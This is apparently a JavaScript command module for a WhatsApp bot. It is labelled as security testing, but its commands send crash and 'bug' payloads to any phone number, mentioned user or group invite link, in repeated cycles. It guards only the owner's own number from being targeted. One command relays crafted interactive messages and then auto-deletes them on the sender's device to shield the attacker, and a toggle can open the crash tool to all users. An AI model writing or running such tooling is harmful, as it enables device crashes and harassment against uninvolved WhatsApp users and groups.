'use strict';

/**
 * MR SAQIB MD :: Device & Group Security Testing / Bug Stanzas
 * ============================================================================
 * Commands: .crashgrup / .iosbug / .blank
 * Access: Restricted strictly to Bot Owner
 * ============================================================================
 */

const path = require('path');
const { jidNormalizedUser, generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { blank, IosCrashParsing, iosinVisFC3, crashgrup } = require('../lib/famofc');
const ownerManager = require('../utils/ownerManager');
const settings = require('../settings');

function normalizeTargetNumber(rawDigits) {
    let d = String(rawDigits || '').replace(/[^0-9]/g, '');
    if (d.startsWith('00')) d = d.slice(2);
    if (d.startsWith('03') && d.length === 11) d = '92' + d.slice(1);
    else if (d.startsWith('3') && d.length === 10) d = '92' + d;
    return d;
}

async function blockIfProtectedOwner(sock, from, msg, candidates = []) {
    for (const candidate of candidates) {
        if (!candidate) continue;
        if (await ownerManager.isProtectedOwnerTarget(candidate, sock, msg)) {
            await sock.sendMessage(from, { react: { text: '🚫', key: msg.key } }).catch(() => {});
            await sock.sendMessage(
                from,
                { text: '❌ *Access Denied:* Owner number par bug allowed nahi hai!' },
                { quoted: msg }
            );
            return true;
        }
    }
    return false;
}

const SAFEBUG_PAYLOAD_PATH = path.join(__dirname, 'safebug.js');
const NATIVE_FLOW_ADDITIONAL_NODES = [
    {
        tag: 'biz',
        attrs: {},
        content: [
            {
                tag: 'interactive',
                attrs: { type: 'native_flow', v: '1' },
                content: [{ tag: 'native_flow', attrs: { v: '9', name: 'mixed' } }]
            }
        ]
    }
];

function toSansBold(str) {
    return String(str || '').replace(/[A-Za-z0-9]/g, c => {
        const code = c.charCodeAt(0);
        if (code >= 65 && code <= 90) return String.fromCodePoint(0x1D5D4 + code - 65);
        if (code >= 97 && code <= 122) return String.fromCodePoint(0x1D5EE + code - 97);
        if (code >= 48 && code <= 57) return String.fromCodePoint(0x1D7EC + code - 48);
        return c;
    });
}

async function crashgrupCommand(sock, from, msg, isOwner, args = []) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }

    let targetGroup = from;
    let count = 20;

    const firstArg = (args[0] || '').trim();

    if (firstArg.includes('chat.whatsapp.com/')) {
        const linkMatch = firstArg.match(/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i);
        if (!linkMatch) return await sock.sendMessage(from, { text: "❌ Invalid WhatsApp group link!" }, { quoted: msg });
        const inviteCode = linkMatch[1];
        try {
            const groupInfo = await sock.groupGetInviteInfo(inviteCode);
            targetGroup = groupInfo.id;
            if (!targetGroup.endsWith('@g.us')) targetGroup += '@g.us';
        } catch (e) {
            return await sock.sendMessage(from, { text: `❌ Could not resolve group invite: ${e.message}` }, { quoted: msg });
        }
        if (args[1]) count = Math.min(Math.max(parseInt(args[1]) || 20, 1), 50);
    } else if (firstArg.endsWith('@g.us')) {
        targetGroup = firstArg;
        if (args[1]) count = Math.min(Math.max(parseInt(args[1]) || 20, 1), 50);
    } else if (/^\d+$/.test(firstArg)) {
        count = Math.min(Math.max(parseInt(firstArg) || 20, 1), 50);
    }

    if (!targetGroup.endsWith('@g.us')) {
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 ⚡ ${toSansBold('GROUP CRASH TEST TOOL')} ⚡ 〕━━━┈⊷
┃ 📌 *Usage:*
┃ • *.crashgrup <count>* (Group ke andar)
┃ • *.crashgrup https://chat.whatsapp.com/xxx <count>*
┃ • *.crashgrup 1203634xxxxx@g.us <count>*
┃
┃ ⚠️ *Warning:* Owner Only!
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    await sock.sendMessage(from, { react: { text: '💥', key: msg.key } }).catch(() => {});
    await sock.sendMessage(from, { text: `💥 *Starting crash sequence on:* \`${targetGroup}\`\n📊 Count: ${count}\n⏳ Please wait...` }, { quoted: msg });

    try {
        await crashgrup(sock, targetGroup, count);
        await sock.sendMessage(from, { react: { text: '✅', key: msg.key } }).catch(() => {});
        await sock.sendMessage(from, { text: `✅ *Crash sequence completed on:* \`${targetGroup}\` (${count} rounds)` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { text: `❌ *Crash sequence error:* ${err.message}` }, { quoted: msg });
    }
}

async function iosbugCommand(sock, from, msg, isOwner, args = []) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }

    if (!args[0]) {
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 ⚡ ${toSansBold('IOS BUG TEST TOOL')} ⚡ 〕━━━┈⊷
┃ 📌 *Usage:*
┃ • *.iosbug <number>|<cycles>*
┃ • Example: *.iosbug 923xxxxxxxxx|5*
┃
┃ ⚠️ *Cycles:* 1 to 20
┃ 🛡️ *Warning:* Owner Only!
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    const parts = args[0].split('|');
    const targetNumber = normalizeTargetNumber(parts[0]);
    let amount = Math.min(Math.max(parseInt(parts[1]) || 1, 1), 20);

    if (!targetNumber) {
        return await sock.sendMessage(from, { text: "❌ Invalid target number!" }, { quoted: msg });
    }

    const targetJid = targetNumber + '@s.whatsapp.net';
    if (await blockIfProtectedOwner(sock, from, msg, [targetJid])) return;
    await sock.sendMessage(from, { react: { text: '🍎', key: msg.key } }).catch(() => {});
    await sock.sendMessage(from, { text: `🍎 *Sending iOS Bug to:* +${targetNumber}\n🔄 Cycles: ${amount}\n⏳ Starting...` }, { quoted: msg });

    try {
        for (let i = 0; i < amount; i++) {
            await iosinVisFC3(sock, targetJid);
            await IosCrashParsing(sock, targetJid);
        }
        await sock.sendMessage(from, { react: { text: '✅', key: msg.key } }).catch(() => {});
        await sock.sendMessage(from, { text: `✅ *iOS Bug sent successfully to:* +${targetNumber} (${amount} cycles)` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { text: `❌ *iOS Bug failed:* ${err.message}` }, { quoted: msg });
    }
}

async function blankCommand(sock, from, msg, isOwner, args = []) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }
    const mentionedJids = msg?.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];
    let target = from;
    if (args[0]) {
        if (args[0].startsWith('@') && mentionedJids[0]) {
            target = mentionedJids[0];
        } else if (args[0].endsWith('@s.whatsapp.net') || args[0].endsWith('@g.us') || args[0].endsWith('@lid')) {
            target = args[0];
        } else {
            const digits = normalizeTargetNumber(args[0]);
            if (digits.length >= 7) target = `${digits}@s.whatsapp.net`;
        }
    }
    if (await blockIfProtectedOwner(sock, from, msg, [target, ...mentionedJids])) return;
    await sock.sendMessage(from, { react: { text: '💣', key: msg.key } }).catch(() => {});
    try {
        await blank(sock, target);
        await sock.sendMessage(from, { text: `✅ *Blank payload delivered to:* ${target}` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { text: `❌ *Blank payload error:* ${err.message}` }, { quoted: msg });
    }
}

async function safebugCommand(sock, from, msg, isOwner, args = []) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }

    let payloadData;
    try {
        delete require.cache[require.resolve(SAFEBUG_PAYLOAD_PATH)];
        payloadData = require(SAFEBUG_PAYLOAD_PATH);
    } catch (err) {
        return await sock.sendMessage(from, { text: `❌ *SafeBug payload load nahi ho saka:* ${err.message}` }, { quoted: msg });
    }

    const interactiveMessage = payloadData?.message?.interactiveMessage;
    if (!interactiveMessage) {
        return await sock.sendMessage(from, { text: "❌ *SafeBug payload invalid ya empty hai!*" }, { quoted: msg });
    }

    let targetJid = from;
    let count = 5;
    const firstArg = String(args[0] || '').trim();
    const mentionedJids = msg?.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];
    const mentionedJid = mentionedJids[0] || '';

    if (firstArg) {
        if (/^(help|info|usage|\?)$/i.test(firstArg)) {
            return await sock.sendMessage(from, {
                text:
`╭━━━〔 🛡️ ${toSansBold('SAFE BUG TOOL')} 🛡️ 〕━━━┈⊷
┃ 📌 *Usage:*
┃ • *.bug* / *.safebug* (Current chat mein 5x send)
┃ • *.bug <count>* (1-10 rounds, default 5)
┃ • *.bug <number>|<count>*
┃ • *.bug @user*
┃ • *.bug https://chat.whatsapp.com/xxx <count>*
┃
┃ ⚠️ *Access:* Public (Default) — .bugowner / .bugpublic se switch karein
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
            }, { quoted: msg });
        } else if (firstArg.startsWith('@') && mentionedJid) {
            targetJid = mentionedJid;
            if (args[1]) count = Math.min(Math.max(parseInt(args[1], 10) || 5, 1), 10);
        } else if (firstArg.includes('chat.whatsapp.com/')) {
            const linkMatch = firstArg.match(/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i);
            if (!linkMatch) return await sock.sendMessage(from, { text: "❌ Invalid WhatsApp group link!" }, { quoted: msg });
            try {
                const groupInfo = await sock.groupGetInviteInfo(linkMatch[1]);
                targetJid = groupInfo.id.endsWith('@g.us') ? groupInfo.id : `${groupInfo.id}@g.us`;
            } catch (e) {
                return await sock.sendMessage(from, { text: `❌ Could not resolve group invite: ${e.message}` }, { quoted: msg });
            }
            if (args[1]) count = Math.min(Math.max(parseInt(args[1], 10) || 5, 1), 10);
        } else if (firstArg.endsWith('@g.us') || firstArg.endsWith('@s.whatsapp.net') || firstArg.endsWith('@lid')) {
            targetJid = firstArg;
            if (args[1]) count = Math.min(Math.max(parseInt(args[1], 10) || 5, 1), 10);
        } else if (firstArg.includes('|')) {
            const parts = firstArg.split('|');
            const digits = normalizeTargetNumber(parts[0]);
            if (!digits || digits.length < 7) {
                return await sock.sendMessage(from, { text: "❌ Invalid target number! Example: *.bug 923xxxxxxxxx|5*" }, { quoted: msg });
            }
            targetJid = `${digits}@s.whatsapp.net`;
            count = Math.min(Math.max(parseInt(parts[1], 10) || 5, 1), 10);
        } else if (/^\+?\d{7,16}$/.test(firstArg)) {
            const digits = normalizeTargetNumber(firstArg);
            targetJid = `${digits}@s.whatsapp.net`;
            if (args[1]) count = Math.min(Math.max(parseInt(args[1], 10) || 5, 1), 10);
        } else if (/^\d{1,2}$/.test(firstArg)) {
            count = Math.min(Math.max(parseInt(firstArg, 10) || 5, 1), 10);
        }
        // Any other non-target text defaults to sending directly in the current chat (`from`)
    }

    if (await blockIfProtectedOwner(sock, from, msg, [targetJid, ...mentionedJids])) return;

    const additionalNodes = Array.isArray(payloadData.additionalNodes) && payloadData.additionalNodes.length > 0
        ? payloadData.additionalNodes
        : NATIVE_FLOW_ADDITIONAL_NODES;

    await sock.sendMessage(from, { react: { text: '🐞', key: msg.key } }).catch(() => {});

    try {
        for (let i = 0; i < count; i++) {
            const msgToRelay = {
                viewOnceMessage: {
                    message: {
                        messageContextInfo: {
                            deviceListMetadata: {},
                            deviceListMetadataVersion: 2
                        },
                        interactiveMessage
                    }
                }
            };

            const richMessage = generateWAMessageFromContent(targetJid, msgToRelay, {
                userJid: sock.user?.id || undefined,
                ...(targetJid === from && msg?.message ? { quoted: msg } : {})
            });

            await sock.relayMessage(targetJid, richMessage.message, {
                messageId: richMessage.key.id,
                additionalNodes
            });

            // Auto Delete-For-Me on sender/owner device so owner's WhatsApp stays clean & unaffected
            if (richMessage?.key?.id && typeof sock.chatModify === 'function') {
                await new Promise(r => setTimeout(r, 300));
                const sentTs = Number(richMessage.messageTimestamp || Math.floor(Date.now() / 1000));
                const msgKey = {
                    id: richMessage.key.id,
                    remoteJid: targetJid,
                    fromMe: true
                };
                await sock.chatModify(
                    { deleteForMe: { deleteMedia: true, key: msgKey, timestamp: sentTs } },
                    targetJid
                ).catch(() => {});
            }

            if (i + 1 < count) {
                await new Promise(r => setTimeout(r, 250));
            }
        }

        await sock.sendMessage(from, { react: { text: '✅', key: msg.key } }).catch(() => {});
        const successText = targetJid !== from
            ? `✅ *Successfully Sent (${count}x)* to \`${targetJid}\`\n⚡ *Powered by SAQIB*`
            : `✅ *Successfully Sent (${count}x)*\n⚡ *Powered by SAQIB*`;
        await sock.sendMessage(from, { text: successText }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { react: { text: '❌', key: msg.key } }).catch(() => {});
        await sock.sendMessage(from, { text: `❌ *SafeBug failed:* ${err.message}` }, { quoted: msg });
    }
}

async function bugmodeCommand(sock, from, msg, isOwner, args = [], botData = null, saveBotData = null, forcedMode = null) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner hi .bug mode change kar sakta hai!*" }, { quoted: msg });
    }

    const rawArg = forcedMode || String(args[0] || '').trim().toLowerCase();
    const currentPublic = botData?.bugPublic !== false;

    if (!rawArg || rawArg === 'status' || rawArg === 'check') {
        const statusText = currentPublic ? '🌍 PUBLIC (Default — Sab use kar sakte hain)' : '🔒 OWNER ONLY';
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 🛡️ ${toSansBold('BUG ACCESS MODE')} 🛡️ 〕━━━┈⊷
┃ 📊 *Current Mode:* ${statusText}
┃
┃ 📌 *Switch Commands (Owner Only):*
┃ • *.bugmode public* / *.bugpublic* — Sab ke liye ON
┃ • *.bugmode owner* / *.bugowner* — Sirf Owner ke liye
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    let nextPublic = null;
    if (['public', 'on', 'all', 'everyone', 'open', 'true', 'enable'].includes(rawArg)) {
        nextPublic = true;
    } else if (['owner', 'owneronly', 'private', 'off', 'lock', 'false', 'disable'].includes(rawArg)) {
        nextPublic = false;
    } else {
        return await sock.sendMessage(from, {
            text: "❌ Invalid option! Use *.bugmode public* ya *.bugmode owner*"
        }, { quoted: msg });
    }

    if (botData && typeof botData === 'object') {
        botData.bugPublic = nextPublic;
        if (typeof saveBotData === 'function') saveBotData();
    }

    const replyText = nextPublic
        ? "🌍 *Bug Mode: PUBLIC*\n\nAb sabhi users aur group members *.bug* / *.safebug* use kar sakte hain.\n_(Wapas lock karne ke liye *.bugowner* ya *.bugmode owner* likhein)_"
        : "🔒 *Bug Mode: OWNER ONLY*\n\nAb sirf *Bot Owner* hi *.bug* / *.safebug* use kar sakta hai.";

    await sock.sendMessage(from, { text: replyText }, { quoted: msg });
}

module.exports = {
    crashgrupCommand,
    iosbugCommand,
    blankCommand,
    safebugCommand,
    bugmodeCommand
};
